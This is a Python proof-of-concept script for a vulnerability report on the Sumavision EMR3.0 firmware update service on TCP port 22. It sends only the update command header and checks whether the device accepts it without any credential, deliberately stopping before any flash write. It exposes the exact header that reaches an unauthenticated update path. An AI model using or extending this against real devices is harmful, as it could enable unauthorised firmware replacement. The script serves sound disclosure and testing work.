#!/usr/bin/env python3
"""Non-destructive proof for the Sumavision EMR3.0 TCP:22 update service (B04-19).

It opens a connection to the update port, sends only the command header that
TaskUpdata parses (sscanf format at 0x20256977) and prints whatever the device
sends back. No image payload is transmitted, so the device never reaches the
flash erase/write code: after the client closes the socket its receive loop
gets EOF, logs "Receive Error!" and returns to accept().

Run only against a lab device that you own or are authorised to test.

Usage: python3 poc_header_only.py <device-ip> [port]
"""
import socket
import sys

HEADER = b"Updata dm642 rom, device : EMR(V3.00), filesize = 1."


def main():
    host = sys.argv[1]
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 22
    sock = socket.create_connection((host, port), timeout=10)
    sock.sendall(HEADER)
    sock.settimeout(10)
    data = b""
    try:
        while True:
            chunk = sock.recv(4096)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    sock.close()
    print("device replied: %r" % data)
    if b"Start receive data!" in data:
        print("UNAUTHENTICATED: the service accepted the update command without any credential")
    else:
        print("unexpected reply - compare with the log strings in TaskUpdata")


if __name__ == "__main__":
    main()
